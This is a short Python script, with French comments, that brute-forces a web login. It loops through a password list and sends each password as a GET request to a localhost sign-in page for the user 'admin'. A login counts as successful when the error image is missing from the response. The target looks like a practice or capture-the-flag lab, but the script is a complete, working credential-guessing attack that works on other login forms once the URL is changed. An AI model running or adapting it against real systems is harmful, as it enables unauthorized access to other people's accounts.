import requests

def bruteforce_login(base_url, username, password_file):
    with open(password_file, 'r') as file:
        passwords = file.read().splitlines()

    for password in passwords:
        # Construis l'URL avec le mot de passe actuel
        login_url = f"{base_url}&username={username}&password={password}&Login=Login#"

        # Envoie la requête GET
        response = requests.get(login_url)

        # Vérifie si la balise d'erreur est absente (succès)
        if '<img src="images/WrongAnswer.gif"' not in response.text:
            print(f"[+] Success! Username: {username}, Password: {password}")
            return
        else:
            print(f"[-] Failed: {password}")

    print("[-] No valid password found.")

if __name__ == "__main__":
    BASE_URL = "http://localhost:8080/index.php?page=signin"
    USERNAME = "admin"
    PASSWORD_FILE = "Common_Password.txt"

    bruteforce_login(BASE_URL, USERNAME, PASSWORD_FILE)
